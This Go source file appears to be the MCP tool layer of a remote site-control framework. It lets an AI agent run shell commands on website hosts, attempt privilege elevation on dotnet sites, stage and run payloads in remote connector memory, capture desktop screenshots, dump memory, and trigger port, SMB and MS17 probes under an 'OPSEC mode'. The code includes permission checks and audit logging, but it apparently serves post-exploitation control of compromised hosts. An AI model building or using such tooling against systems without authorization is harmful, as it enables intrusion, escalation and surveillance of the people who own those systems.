				resp, err := s.app.FileRead(ctx, actor, args.SiteID, fsmanager.ReadRequest{
					Path:         args.Path,
					Mode:         args.Mode,
					Offset:       args.Offset,
					StartLine:    args.StartLine,
					Limit:        args.Limit,
					AllowedRoots: roots,
				})
				if err != nil {
					return errToolResult(err), nil, nil
				}
				return nil, toMap(resp), nil
			},
		),
		newToolSpec(
			"file_download",
			"Download a remote file via chunked transfer into this site's workspace downloads directory (fs.manager plugin; denied by default unless file:read is authorized for this site in NoOne Desktop).",
			"file_read",
			app.ScopeFileRead,
			[]string{"file.download", "mcp.file_download"},
			func(ctx context.Context, req *mcp.CallToolRequest, args fileDownloadArgs) (*mcp.CallToolResult, map[string]any, error) {
				ctx, cleanup := withToolContext(ctx, req)
				defer cleanup()
				actor := actorFromCtx(ctx)
				roots, denied := s.authorizePluginTool(ctx, actor, "file_download", args.SiteID, args.Path, app.ScopeFileRead)
				if denied != nil {
					return denied, nil, nil
				}
				saveAs := strings.TrimSpace(args.SaveAs)
				if saveAs == "" {
					saveAs = fsmanager.RemoteBaseName(args.Path)
				}
				siteDownloadsDir := filepath.Join(s.app.DownloadsDir(), "mcp", filepath.Base(args.SiteID))
				resp, err := s.app.FileDownloadToDir(ctx, actor, args.SiteID, args.Path, siteDownloadsDir, saveAs, fsmanager.DefaultChunkSize, roots)
				if err != nil {
					return errToolResult(err), nil, nil
				}
				return nil, toMap(resp), nil
			},
		),
		newToolSpec(
			"file_archive_list",
			"Inspect entries inside a remote ZIP archive with pre-extraction security checks (absolute paths, traversal, symlink escapes, control characters, and case conflicts) within authorized roots (archive.pack plugin; denied by default unless file:read is authorized for this site in NoOne Desktop).",
			"file_read",
			app.ScopeFileRead,
			[]string{"file.archive.list", "mcp.file_archive_list"},
			func(ctx context.Context, req *mcp.CallToolRequest, args fileArchiveListArgs) (*mcp.CallToolResult, map[string]any, error) {
				ctx, cleanup := withToolContext(ctx, req)
				defer cleanup()
				actor := actorFromCtx(ctx)
				roots, denied := s.authorizePluginTool(ctx, actor, "file_archive_list", args.SiteID, args.Archive, app.ScopeFileRead)
				if denied != nil {
					return denied, nil, nil
				}
				resp, err := s.app.FileListArchive(ctx, actor, args.SiteID, app.FileListArchiveRequest{
					Archive:      args.Archive,
					Format:       args.Format,
					Page:         args.Page,
					PageSize:     args.PageSize,
					Filter:       args.Filter,
					Password:     args.Password,
					AllowedRoots: roots,
				})
				if err != nil {
					return errToolResult(err), nil, nil
				}
				return nil, toMap(resp), nil
			},
		),
	}
}

func (s *Server) fileWriteTools() []ToolSpec {
	return []ToolSpec{
		newToolSpec(
			"file_write",
			"Write UTF-8 text content (<= 512 KiB) to a remote file within authorized roots (fs.manager plugin; denied by default unless file:write is authorized for this site in NoOne Desktop).",
			"file_write",
			app.ScopeFileWrite,
			[]string{"file.write", "mcp.file_write"},
			func(ctx context.Context, req *mcp.CallToolRequest, args fileWriteArgs) (*mcp.CallToolResult, map[string]any, error) {
				ctx, cleanup := withToolContext(ctx, req)
				defer cleanup()
				actor := actorFromCtx(ctx)
				roots, denied := s.authorizePluginTool(ctx, actor, "file_write", args.SiteID, args.Path, app.ScopeFileWrite)
				if denied != nil {
					return denied, nil, nil
				}
				overwrite := true
				if args.Overwrite != nil {
					overwrite = *args.Overwrite
				}
				resp, err := s.app.FileWrite(ctx, actor, args.SiteID, fsmanager.WriteRequest{
					Path:          args.Path,
					Content:       []byte(args.Content),
					CreateParents: args.CreateParents,
					Overwrite:     overwrite,
					AllowedRoots:  roots,
				})
				if err != nil {
					return errToolResult(err), nil, nil
				}
				return nil, toMap(resp), nil
			},
		),
		newToolSpec(
			"file_upload",
			"Upload file bytes (base64 or site-scoped workspace local file) via chunked transfer with SHA-256 verification (fs.manager plugin; denied by default unless file:write is authorized for this site in NoOne Desktop).",
			"file_write",
			app.ScopeFileWrite,
			[]string{"file.upload", "mcp.file_upload"},
			func(ctx context.Context, req *mcp.CallToolRequest, args fileUploadArgs) (*mcp.CallToolResult, map[string]any, error) {
				ctx, cleanup := withToolContext(ctx, req)
				defer cleanup()
				actor := actorFromCtx(ctx)
				roots, denied := s.authorizePluginTool(ctx, actor, "file_upload", args.SiteID, args.Path, app.ScopeFileWrite)
				if denied != nil {
					return denied, nil, nil
				}
				hasLocal := strings.TrimSpace(args.LocalPath) != ""
				hasBase64 := args.ContentBase64 != ""
				if !hasLocal && !hasBase64 {
					return errToolResult(fmt.Errorf("%w: either content_base64 or local_path is required", app.ErrInvalidInput)), nil, nil
				}
				if hasLocal && hasBase64 {
					return errToolResult(fmt.Errorf("%w: specify either content_base64 or local_path, not both", app.ErrInvalidInput)), nil, nil
				}
				overwrite := true
				if args.Overwrite != nil {
					overwrite = *args.Overwrite
				}
				opts := fsmanager.TransferOptions{
					ChunkSize:         fsmanager.DefaultChunkSize,
					ChecksumAlgorithm: fsmanager.ChecksumSHA256,
					Overwrite:         &overwrite,
				}
				if hasLocal {
					siteDownloadsDir := filepath.Join(s.app.DownloadsDir(), "mcp", filepath.Base(args.SiteID))
					safeLocal, err := fsmanager.EnsureWithinLocalDir(siteDownloadsDir, args.LocalPath)
					if err != nil {
						scopes, effectiveRoots, expiresAt, expired := s.app.EffectiveSitePluginPermission(ctx, args.SiteID)
						authScope := &store.ActivityAuthScope{
							RequiredScope: app.ScopeFileWrite,
							Scopes:        scopes,
							AllowedRoots:  effectiveRoots,
							Expired:       expired,
						}
						if expiresAt != nil {
							authScope.ExpiresAt = *expiresAt
						}
						s.app.LogMCPDeniedWithDetails(ctx, actor.ClientID, actor.RequestID, "mcp.file_upload", args.SiteID, args.Path, "permission_denied", &store.ActivityDetails{
							Summary: "Local upload source outside site downloads directory",
							Params: map[string]any{
								"tool":           "file_upload",
								"requested_path": args.Path,
								"local_path":     filepath.Base(args.LocalPath),
								"create_parents": args.CreateParents,
								"overwrite":      overwrite,
							},
							TargetPath: args.Path,
							AuthScope:  authScope,
							Result: map[string]any{
								"error_code":    "permission_denied",
								"error_message": err.Error(),
							},
							HighRisk: true,
						})
						return errToolResult(err), nil, nil
					}
					if !overwrite {
						exists, existsErr := s.app.FilePathExistsWithRoots(ctx, args.SiteID, args.Path, roots)
						if existsErr != nil {
							return errToolResult(existsErr), nil, nil
						}
						if exists {
							return errToolResult(&fsmanager.Error{Code: "already_exists", Message: "file already exists: " + args.Path}), nil, nil
						}
					}
					resp, err := s.app.FileUploadLocalWithOptions(ctx, actor, args.SiteID, args.Path, safeLocal, args.CreateParents, opts, roots)
					if err != nil {
						return errToolResult(err), nil, nil
					}
					return nil, toMap(resp), nil
				}
				if base64.StdEncoding.DecodedLen(len(args.ContentBase64)) > maxMCPInlineUploadBytes {
					return errToolResult(&fsmanager.Error{Code: "payload_too_large", Message: "content_base64 exceeds 2 MiB limit; stage file locally and use local_path"}), nil, nil
				}
				raw, err := base64.StdEncoding.DecodeString(args.ContentBase64)
				if err != nil {
					return errToolResult(fmt.Errorf("invalid content_base64: %w", err)), nil, nil
				}
				if len(raw) > maxMCPInlineUploadBytes {
					return errToolResult(&fsmanager.Error{Code: "payload_too_large", Message: "content_base64 exceeds 2 MiB limit; stage file locally and use local_path"}), nil, nil
				}
				if !overwrite {
					exists, existsErr := s.app.FilePathExistsWithRoots(ctx, args.SiteID, args.Path, roots)
					if existsErr != nil {
						return errToolResult(existsErr), nil, nil
					}
					if exists {
						return errToolResult(&fsmanager.Error{Code: "already_exists", Message: "file already exists: " + args.Path}), nil, nil
					}
				}
				resp, err := s.app.FileUploadReaderWithOptions(ctx, actor, args.SiteID, args.Path, bytes.NewReader(raw), int64(len(raw)), args.CreateParents, opts, roots)
				if err != nil {
					return errToolResult(err), nil, nil
				}
				return nil, toMap(resp), nil
			},
		),
		newToolSpec(
			"file_delete",
			"Delete a remote file or directory (default recursive=false) within authorized roots (fs.manager plugin; denied by default unless file:write is authorized for this site in NoOne Desktop).",
			"file_write",
			app.ScopeFileWrite,
			[]string{"file.delete", "mcp.file_delete"},
			func(ctx context.Context, req *mcp.CallToolRequest, args fileDeleteArgs) (*mcp.CallToolResult, map[string]any, error) {
				ctx, cleanup := withToolContext(ctx, req)
				defer cleanup()
				actor := actorFromCtx(ctx)
				roots, denied := s.authorizePluginTool(ctx, actor, "file_delete", args.SiteID, args.Path, app.ScopeFileWrite)
				if denied != nil {
					return denied, nil, nil
				}
				resp, err := s.app.FileDelete(ctx, actor, args.SiteID, fsmanager.DeleteRequest{
					Path:         args.Path,
					Recursive:    args.Recursive,
					AllowedRoots: roots,
				})
				if err != nil {
					return errToolResult(err), nil, nil
				}
				return nil, toMap(resp), nil
			},
		),
		newToolSpec(
			"file_archive",
			"Compress one or more remote files or directories into a ZIP archive within authorized roots, with optional compression level and ZipCrypto password encryption (archive.pack plugin; denied by default unless file:write is authorized for this site in NoOne Desktop).",
			"file_write",
			app.ScopeFileWrite,
			[]string{"file.archive", "mcp.file_archive"},
			func(ctx context.Context, req *mcp.CallToolRequest, args fileArchiveArgs) (*mcp.CallToolResult, map[string]any, error) {
				ctx, cleanup := withToolContext(ctx, req)
				defer cleanup()
				actor := actorFromCtx(ctx)
				roots, denied := s.authorizePluginTool(ctx, actor, "file_archive", args.SiteID, args.Output, app.ScopeFileWrite)
				if denied != nil {
					return denied, nil, nil
				}
				resp, err := s.app.FilePackArchive(ctx, actor, args.SiteID, app.FileArchiveRequest{
					Paths:        args.Paths,
					Output:       args.Output,
					Format:       args.Format,
					Level:        args.Level,
					Password:     args.Password,
					Overwrite:    args.Overwrite,
					IncludeRoot:  args.IncludeRoot,
					AllowedRoots: roots,
				})
				if err != nil {
					return errToolResult(err), nil, nil
				}
				return nil, toMap(resp), nil
			},
		),
		newToolSpec(
			"file_copy",
			"Copy a remote file or directory to another path within authorized roots (fs.manager plugin; denied by default unless file:write is authorized for this site in NoOne Desktop).",
			"file_write",
			app.ScopeFileWrite,
			[]string{"file.copy", "mcp.file_copy"},
			func(ctx context.Context, req *mcp.CallToolRequest, args fileCopyArgs) (*mcp.CallToolResult, map[string]any, error) {
				ctx, cleanup := withToolContext(ctx, req)
				defer cleanup()
				actor := actorFromCtx(ctx)
				roots, denied := s.authorizePluginTool(ctx, actor, "file_copy", args.SiteID, args.NewPath, app.ScopeFileWrite)
				if denied != nil {
					return denied, nil, nil
				}
				resp, err := s.app.FileCopy(ctx, actor, args.SiteID, fsmanager.CopyRequest{
					Path:          args.Path,
					NewPath:       args.NewPath,
					Overwrite:     args.Overwrite,
					Recursive:     args.Recursive,
					CreateParents: args.CreateParents,
					AllowedRoots:  roots,
				})
				if err != nil {
					return errToolResult(err), nil, nil
				}
				return nil, toMap(resp), nil
			},
		),
		newToolSpec(
			"file_archive_extract",
			"Safely extract a remote ZIP archive into a target directory within authorized roots after validating against absolute paths, '..' traversal, symlink escapes, control characters, and case conflicts; pass password for ZipCrypto-encrypted entries (archive.pack plugin; denied by default unless file:write is authorized for this site in NoOne Desktop).",
			"file_write",
			app.ScopeFileWrite,
			[]string{"file.archive.extract", "mcp.file_archive_extract"},
			func(ctx context.Context, req *mcp.CallToolRequest, args fileArchiveExtractArgs) (*mcp.CallToolResult, map[string]any, error) {
				ctx, cleanup := withToolContext(ctx, req)
				defer cleanup()
				actor := actorFromCtx(ctx)
				roots, denied := s.authorizePluginTool(ctx, actor, "file_archive_extract", args.SiteID, args.Output, app.ScopeFileWrite)
				if denied != nil {
					return denied, nil, nil
				}
				resp, err := s.app.FileExtractArchive(ctx, actor, args.SiteID, app.FileExtractArchiveRequest{
					Archive:       args.Archive,
					Output:        args.Output,
					Format:        args.Format,
					Overwrite:     args.Overwrite,
					MaxFiles:      args.MaxFiles,
					MaxTotalBytes: args.MaxTotalBytes,
					Password:      args.Password,
					AllowedRoots:  roots,
				})
				if err != nil {
					return errToolResult(err), nil, nil
				}
				return nil, toMap(resp), nil
			},
		),
	}
}

func (s *Server) cmdExecTools() []ToolSpec {
	return []ToolSpec{
		newToolSpec(
			"exec_command",
			"Execute a shell command on a website host (cmd.exec plugin; denied by default unless cmd:exec is authorized for this site in NoOne Desktop).",
			"cmd_exec",
			app.ScopeCmdExec,
			[]string{"cmd.exec", "mcp.exec_command"},
			func(ctx context.Context, req *mcp.CallToolRequest, args execCommandArgs) (*mcp.CallToolResult, map[string]any, error) {
				ctx, cleanup := withToolContext(ctx, req)
				defer cleanup()
				actor := actorFromCtx(ctx)
				if _, denied := s.authorizePluginTool(ctx, actor, "exec_command", args.SiteID, args.Cwd, app.ScopeCmdExec); denied != nil {
					return denied, nil, nil
				}
				resp, err := s.app.ExecCommand(ctx, actor, args.SiteID, cmdexec.ExecRequest{
					Cmd:             args.Cmd,
					Cwd:             args.Cwd,
					Shell:           args.Shell,
					ShellPath:       args.ShellPath,
					CommandTemplate: args.CommandTemplate,
					Encoding:        args.Encoding,
					Identity:        args.Identity,
					TimeoutMS:       args.TimeoutMS,
					EnforceOpsec:    true,
				})
				if err != nil {
					return errToolResult(err), nil, nil
				}
				return nil, toMap(resp), nil
			},
		),
	}
}

func (s *Server) privilegeTools() []ToolSpec {
	return []ToolSpec{
		newToolSpec(
			"get_site_privilege_status",
			"Query site privilege status, current identity, candidate chains, and elevated capability metadata (requires per-site priv:read authorization; projected to dotnet sites).",
			"privilege",
			app.ScopePrivRead,
			[]string{"privilege.status", "mcp.get_site_privilege_status"},
			func(ctx context.Context, req *mcp.CallToolRequest, args siteIDArgs) (*mcp.CallToolResult, map[string]any, error) {
				ctx, cleanup := withToolContext(ctx, req)
				defer cleanup()
				actor := actorFromCtx(ctx)
				if _, denied := s.authorizePluginTool(ctx, actor, "get_site_privilege_status", args.SiteID, "", app.ScopePrivRead); denied != nil {
					return denied, nil, nil
				}
				resp, err := s.app.GetSitePrivilege(ctx, actor, args.SiteID)
				if err != nil {
					return errToolResult(err), nil, nil
				}
				return nil, toMap(resp), nil
			},
		),
		newToolSpec(
			"elevate_site",
			"Attempt privilege elevation on a dotnet site using eligible chains and return per-chain attempts (requires per-site priv:manage authorization).",
			"privilege",
			app.ScopePrivManage,
			[]string{"privilege.elevate", "mcp.elevate_site"},
			func(ctx context.Context, req *mcp.CallToolRequest, args elevateSiteArgs) (*mcp.CallToolResult, map[string]any, error) {
				ctx, cleanup := withToolContext(ctx, req)
				defer cleanup()
				actor := actorFromCtx(ctx)
				if _, denied := s.authorizePluginTool(ctx, actor, "elevate_site", args.SiteID, "", app.ScopePrivManage); denied != nil {
					return denied, nil, nil
				}
				resp, err := s.app.ElevateSite(ctx, actor, args.SiteID, privilege.ElevateRequest{
					AllowFileDrop: args.AllowFileDrop,
					Chains:        args.Chains,
				})
				if err != nil {
					return errToolResult(err), nil, nil
				}
				return nil, toMap(resp), nil
			},
		),
		newToolSpec(
			"unelevate_site",
			"Release the active elevated capability on a dotnet site and clean target-side handles (requires per-site priv:manage authorization).",
			"privilege",
			app.ScopePrivManage,
			[]string{"privilege.unelevate", "mcp.unelevate_site"},
			func(ctx context.Context, req *mcp.CallToolRequest, args siteIDArgs) (*mcp.CallToolResult, map[string]any, error) {
				ctx, cleanup := withToolContext(ctx, req)
				defer cleanup()
				actor := actorFromCtx(ctx)
				if _, denied := s.authorizePluginTool(ctx, actor, "unelevate_site", args.SiteID, "", app.ScopePrivManage); denied != nil {
					return denied, nil, nil
				}
				resp, err := s.app.UnelevateSite(ctx, actor, args.SiteID)
				if err != nil {
					return errToolResult(err), nil, nil
				}
				return nil, toMap(resp), nil
			},
		),
	}
}

func (s *Server) pluginManageTools() []ToolSpec {
	return []ToolSpec{
		newToolSpec(
			"list_plugins",
			"List cached remote plugins and built-in plugin compatibility for a website (denied by default unless plugin:manage is authorized for this site in NoOne Desktop).",
			"plugin_manage",
			app.ScopePluginManage,
			[]string{"plugin.list", "mcp.list_plugins"},
			func(ctx context.Context, req *mcp.CallToolRequest, args listPluginsArgs) (*mcp.CallToolResult, map[string]any, error) {
				ctx, cleanup := withToolContext(ctx, req)
				defer cleanup()
				actor := actorFromCtx(ctx)
				if _, denied := s.authorizePluginTool(ctx, actor, "list_plugins", args.SiteID, "", app.ScopePluginManage); denied != nil {
					return denied, nil, nil
				}
				resp, err := s.app.ListSitePlugins(ctx, actor, args.SiteID)
				if err != nil {
					return errToolResult(err), nil, nil
				}
				return nil, toMap(resp), nil
			},
		),
		newToolSpec(
			"load_plugin",
			"Stage a built-in or custom plugin payload into remote connector memory (denied by default unless plugin:manage is authorized for this site in NoOne Desktop).",
			"plugin_manage",
			app.ScopePluginManage,
			[]string{"plugin.load", "mcp.load_plugin"},
			func(ctx context.Context, req *mcp.CallToolRequest, args loadPluginArgs) (*mcp.CallToolResult, map[string]any, error) {
				ctx, cleanup := withToolContext(ctx, req)
				defer cleanup()
				actor := actorFromCtx(ctx)
				targetPlugin := strings.TrimSpace(args.BuiltinID)
				if targetPlugin == "" {
					targetPlugin = strings.TrimSpace(args.PluginID)
				}
				if _, denied := s.authorizePluginTool(ctx, actor, "load_plugin", args.SiteID, targetPlugin, app.ScopePluginManage); denied != nil {
					return denied, nil, nil
				}
				resp, err := s.app.LoadSitePlugin(ctx, actor, args.SiteID, app.LoadSitePluginInput{
					BuiltinID:     args.BuiltinID,
					PluginID:      args.PluginID,
					PluginVer:     args.PluginVer,
					Entry:         args.Entry,
					PayloadBase64: args.PayloadBase64,
				})
				if err != nil {
					return errToolResult(err), nil, nil
				}
				return nil, toMap(resp), nil
			},
		),
		newToolSpec(
			"exec_plugin",
			"Invoke a cached or inline custom plugin on a remote website (denied by default unless plugin:manage is authorized for this site in NoOne Desktop).",
			"plugin_manage",
			app.ScopePluginManage,
			[]string{"plugin.exec", "mcp.exec_plugin"},
			func(ctx context.Context, req *mcp.CallToolRequest, args execPluginArgs) (*mcp.CallToolResult, map[string]any, error) {
				ctx, cleanup := withToolContext(ctx, req)
				defer cleanup()
				actor := actorFromCtx(ctx)
				pluginID := strings.TrimSpace(args.PluginID)
				roots, denied := s.authorizePluginTool(ctx, actor, "exec_plugin", args.SiteID, pluginID, app.ScopePluginManage)
				if denied != nil {
					return denied, nil, nil
				}
				effectiveArgs, deniedPath, pathErr := enforceBuiltinPluginAllowedRoots(pluginID, args.Args, roots)
				if pathErr != nil {
					return s.denyBuiltinPluginPath(ctx, actor, "exec_plugin", args.SiteID, app.ScopePluginManage, pluginID, deniedPath, pathErr), nil, nil
				}
				if extraDenied := s.authorizeHTTPDownloadExecPlugin(ctx, actor, args.SiteID, pluginID, effectiveArgs); extraDenied != nil {
					return extraDenied, nil, nil
				}
				if builtinDenied := s.authorizeBuiltinExecPlugin(ctx, actor, args.SiteID, pluginID, effectiveArgs); builtinDenied != nil {
					return builtinDenied, nil, nil
				}
				resp, err := s.app.ExecSitePlugin(ctx, actor, args.SiteID, app.ExecSitePluginInput{
					PluginID:      args.PluginID,
					PluginVer:     args.PluginVer,
					Entry:         args.Entry,
					PayloadBase64: args.PayloadBase64,
					Cache:         args.Cache,
					Args:          effectiveArgs,
					TimeoutMS:     args.TimeoutMS,
				})
				if err != nil {
					return errToolResult(err), nil, nil
				}
				s.filterHTTPDownloadExecPluginResult(ctx, args.SiteID, pluginID, effectiveArgs, roots, resp)
				return nil, toMap(resp), nil
			},
		),
		newToolSpec(
			"unload_plugin",
			"Evict a cached plugin (or '*' for all plugins) from remote connector memory (denied by default unless plugin:manage is authorized for this site in NoOne Desktop).",
			"plugin_manage",
			app.ScopePluginManage,
			[]string{"plugin.unload", "mcp.unload_plugin"},
			func(ctx context.Context, req *mcp.CallToolRequest, args unloadPluginArgs) (*mcp.CallToolResult, map[string]any, error) {
				ctx, cleanup := withToolContext(ctx, req)
				defer cleanup()
				actor := actorFromCtx(ctx)
				if _, denied := s.authorizePluginTool(ctx, actor, "unload_plugin", args.SiteID, strings.TrimSpace(args.PluginID), app.ScopePluginManage); denied != nil {
					return denied, nil, nil
				}
				resp, err := s.app.UnloadSitePlugin(ctx, actor, args.SiteID, args.PluginID)
				if err != nil {
					return errToolResult(err), nil, nil
				}
				return nil, toMap(resp), nil
			},
		),
		newToolSpec(
			"capture_desktop",
			"Probe target graphical sessions or capture desktop PNG screenshots on Java and Windows .NET targets (requires per-site plugin:manage authorization; inline image data defaults to off).",
			"plugin_manage",
			app.ScopePluginManage,
			[]string{"desktop.screenshot.probe", "desktop.screenshot.capture", "mcp.capture_desktop"},
			func(ctx context.Context, req *mcp.CallToolRequest, args captureDesktopArgs) (*mcp.CallToolResult, map[string]any, error) {
				ctx, cleanup := withToolContext(ctx, req)
				defer cleanup()
				actor := actorFromCtx(ctx)
				outputPath := strings.TrimSpace(args.OutputPath)
				roots, denied := s.authorizePluginTool(ctx, actor, "capture_desktop", args.SiteID, outputPath, app.ScopePluginManage)
				if denied != nil {
					return denied, nil, nil
				}
				rawArgs := buildCaptureDesktopArgs(args)
				effectiveArgs, deniedPath, pathErr := enforceBuiltinPluginAllowedRoots(assets.PluginIDDesktopScreenshot, rawArgs, roots)
				if pathErr != nil {
					return s.denyBuiltinPluginPath(ctx, actor, "capture_desktop", args.SiteID, app.ScopePluginManage, assets.PluginIDDesktopScreenshot, deniedPath, pathErr), nil, nil
				}
				resp, err := s.app.ExecSitePlugin(ctx, actor, args.SiteID, app.ExecSitePluginInput{
					BuiltinID: assets.PluginIDDesktopScreenshot,
					PluginID:  assets.PluginIDDesktopScreenshot,
					Args:      effectiveArgs,
				})
				if err != nil {
					return errToolResult(err), nil, nil
				}
				result := toMap(resp)
				if !args.Inline {
					return nil, result, nil
				}
				encoded := strings.TrimSpace(resp.Result["image_base64"])
				if encoded == "" {
					return nil, result, nil
				}
				raw, decodeErr := base64.StdEncoding.DecodeString(encoded)
				if decodeErr != nil {
					return errToolResult(decodeErr), nil, nil
				}
				return &mcp.CallToolResult{
					Content: []mcp.Content{&mcp.ImageContent{Data: raw, MIMEType: "image/png"}},
				}, result, nil
			},
		),
	}
}

func builtinPluginAction(args map[string]string) string {
	if act := strings.ToLower(strings.TrimSpace(args["action"])); act != "" {
		return act
	}
	return strings.ToLower(strings.TrimSpace(args["a"]))
}

func builtinExecPluginPolicy(pluginID string, args map[string]string) (requiredScope, opsecOp string) {
	pid := strings.ToLower(strings.TrimSpace(pluginID))
	act := builtinPluginAction(args)

	switch pid {
	case cmdexec.PluginID:
		return app.ScopeCmdExec, opsec.OperationCommandExec
	case fsmanager.PluginID:
		switch act {
		case "list", "read", "stat", "download", "hash", "exists", "pwd":
			return app.ScopeFileRead, ""
		case "upload":
			return app.ScopeFileWrite, opsec.OperationFileUpload
		case "delete", "remove", "rm", "unlink":
			return app.ScopeFileWrite, opsec.OperationFileDelete
		case "mkdir":
			return app.ScopeFileWrite, opsec.OperationFileMkdir
		case "rename", "move", "mv":
			return app.ScopeFileWrite, opsec.OperationFileRename
		case "setattr", "chmod", "touch", "attributes":
			return app.ScopeFileWrite, opsec.OperationFileSetAttr
		default:
			return app.ScopeFileWrite, opsec.OperationFileWrite
		}
	case assets.PluginIDArchivePack:
		if act == "list" {
			return app.ScopeFileRead, ""
		}
		return app.ScopeFileWrite, opsec.OperationFileWrite
	case assets.PluginIDDBInspector:
		return app.ScopeDBRead, opsec.OperationDatabaseQuery
	case dbmanager.PluginID:
		switch act {
		case "ping", "test", "open", "close", "drivers", "catalog", "schemas", "tables", "columns", "query", "fetch", "info", "capabilities":
			return app.ScopeDBRead, opsec.OperationDatabaseQuery
		default:
			return app.ScopeDBWrite, opsec.OperationDatabaseExec
		}
	case portscan.PluginID:
		return app.ScopePortScan, opsec.OperationPortScan
	case recon.PluginID:
		switch act {
		case recon.ActionDNSBulk:
			return app.ScopePortScan, opsec.OperationDNSBulk
		case recon.ActionDNSQuery:
			return app.ScopePortScan, opsec.OperationDNSQuery
		case recon.ActionTCPProbe:
			return app.ScopePortScan, opsec.OperationTCPProbe
		case recon.ActionICMPProbe:
			return app.ScopePortScan, opsec.OperationICMPProbe
		case recon.ActionUDPProbe:
			return app.ScopePortScan, opsec.OperationUDPProbe
		case recon.ActionSMBProbe:
			return app.ScopePortScan, opsec.OperationSMBProbe
		case recon.ActionNetBIOS:
			return app.ScopePortScan, opsec.OperationNetBIOSProbe
		case recon.ActionOXIDProbe:
			return app.ScopePortScan, opsec.OperationOXIDProbe
		case recon.ActionMS17Probe:
			return app.ScopePortScan, opsec.OperationMS17Probe
		default:
			return app.ScopePortScan, opsec.OperationPortScan
		}
	case procnet.PluginID:
		return app.ScopeProcNet, opsec.OperationProcNet
	case httprepeater.PluginID:
		return app.ScopeHTTPRepeater, opsec.OperationHTTPRepeater
	case assets.PluginIDMemoryDump:
		switch act {
		case "", "dump":
			return "", opsec.OperationJavaInspectorHeapDump
		case "histogram":
			return "", opsec.OperationJavaInspectorHeapHistogram
		case "info":
			return "", opsec.OperationJavaInspectorRead
		default:
			return "", opsec.OperationPluginExec
		}
	case assets.PluginIDHTTPDownload:
		switch act {
		case httpdownload.ActionStatus, httpdownload.ActionList:
			return "", ""
		default:
			return "", opsec.OperationHTTPDownload
		}
	default:
		return "", opsec.OperationPluginExec
	}
}

func (s *Server) authorizeBuiltinExecPlugin(
	ctx context.Context,
	actor app.Actor,
	siteID string,
	pluginID string,
	args map[string]string,
) *mcp.CallToolResult {
	extraScope, opsecOp := builtinExecPluginPolicy(pluginID, args)
	if extraScope != "" {
		if _, denied := s.authorizePluginTool(ctx, actor, "exec_plugin", siteID, pluginID, extraScope); denied != nil {
			return denied
		}
	}
	if opsecOp == "" {
		return nil
	}
	op, ok := opsec.Lookup(opsecOp)
	if !ok || !op.NoOpsec {
		return nil
	}
	if op.ID == opsec.OperationCommandExec && s.opsecEnabled(ctx) {
		blockedErr := &cmdexec.Error{
			Code:    cmdexec.CodeOpsecBlocked,
			Message: "OPSEC mode blocked command execution; disable OPSEC in the warning or while creating the shell connection to continue",
		}
		scopes, effectiveRoots, expiresAt, expired := s.app.EffectiveSitePluginPermission(ctx, siteID)
		authScope := &store.ActivityAuthScope{
			RequiredScope: app.ScopeCmdExec,
			Scopes:        scopes,
			AllowedRoots:  effectiveRoots,
			Expired:       expired,
		}
		if expiresAt != nil {
			authScope.ExpiresAt = *expiresAt
		}
		s.app.LogMCPDeniedWithDetails(ctx, actor.ClientID, actor.RequestID, "mcp.exec_plugin", siteID, pluginID, blockedErr.Code, &store.ActivityDetails{
			Summary: "MCP plugin execution blocked by OPSEC mode",
			Params: map[string]any{
				"tool":            "exec_plugin",
				"plugin_id":       pluginID,
				"opsec_operation": op.ID,
			},
			TargetPath: pluginID,
			AuthScope:  authScope,
			Result: map[string]any{
				"error_code":    blockedErr.Code,
				"error_message": blockedErr.Error(),
			},
			HighRisk: true,
		})
		return errToolResult(blockedErr)
	}
	return nil
}

func buildCaptureDesktopArgs(args captureDesktopArgs) map[string]string {
	out := map[string]string{}
	if action := strings.TrimSpace(args.Action); action != "" {
		out["action"] = action
	}
	if target := strings.TrimSpace(args.Target); target != "" {
		out["target"] = target
	}
	if args.DisplayIndex != nil {
		out["display_index"] = strconv.Itoa(*args.DisplayIndex)
	}
	if outputPath := strings.TrimSpace(args.OutputPath); outputPath != "" {
		out["output_path"] = outputPath
	}
	if args.Overwrite {
		out["overwrite"] = "1"
	}
	if args.Inline {
		out["inline"] = "1"
	} else {
		out["inline"] = "0"
	}
	if args.MaxInlineBytes != nil {
		out["max_inline_bytes"] = strconv.Itoa(*args.MaxInlineBytes)
	}
	return out
}

type dbListConnectionsArgs struct {
	SiteID string `json:"site_id" jsonschema:"Target site ID"`
}

type dbInspectArgs struct {
	SiteID       string `json:"site_id" jsonschema:"Target site ID"`
	ConnectionID string `json:"connection_id,omitempty" jsonschema:"Saved database connection ID belonging to the site (optional when action is site_connections or discover)"`
	Action       string `json:"action" jsonschema:"Catalog inspection action: databases, schemas, objects, tables, views, columns, indexes, constraints, foreign_keys, triggers, routines, ddl, capabilities, drivers, or site_connections (discover)"`
	Database     string `json:"database,omitempty" jsonschema:"Optional database name override"`
	Schema       string `json:"schema,omitempty" jsonschema:"Optional schema/owner name"`
	Table        string `json:"table,omitempty" jsonschema:"Optional table or view name"`
	NamePattern  string `json:"name_pattern,omitempty" jsonschema:"Optional substring pattern to filter object names"`
	Limit        int    `json:"limit,omitempty" jsonschema:"Optional maximum number of catalog items to return"`
}

type dbQueryArgs struct {
	SiteID       string `json:"site_id" jsonschema:"Target site ID"`
	ConnectionID string `json:"connection_id" jsonschema:"Saved database connection ID belonging to the site"`
	SQL          string `json:"sql,omitempty" jsonschema:"Read-only SQL query to execute"`
	CursorID     string `json:"cursor_id,omitempty" jsonschema:"Optional cursor ID from a previous db_query page"`
	SessionID    string `json:"session_id,omitempty" jsonschema:"Optional stateful database session ID for cursor pagination"`
	MaxRows      int    `json:"max_rows,omitempty" jsonschema:"Optional maximum rows per page (default 200, max 1000)"`
	MaxBytes     int    `json:"max_bytes,omitempty" jsonschema:"Optional JSON byte budget (max 524288)"`
	TimeoutMS    int    `json:"timeout_ms,omitempty" jsonschema:"Optional query timeout in milliseconds (max 30000)"`
}

type dbExecuteArgs struct {
	SiteID       string   `json:"site_id" jsonschema:"Target site ID"`
	ConnectionID string   `json:"connection_id" jsonschema:"Saved database connection ID belonging to the site"`
	SQL          string   `json:"sql,omitempty" jsonschema:"SQL statement or multi-statement script to execute"`
	Statements   []string `json:"statements,omitempty" jsonschema:"Optional explicit list of SQL statements to execute"`
	Atomic       bool     `json:"atomic,omitempty" jsonschema:"When true, execute all statements atomically inside a single transaction"`
	SessionID    string   `json:"session_id,omitempty" jsonschema:"Optional active stateful database session ID"`
	MaxRows      int      `json:"max_rows,omitempty" jsonschema:"Optional maximum rows returned from result sets (default 200, max 1000)"`
	TimeoutMS    int      `json:"timeout_ms,omitempty" jsonschema:"Optional execution timeout in milliseconds (max 30000)"`
}

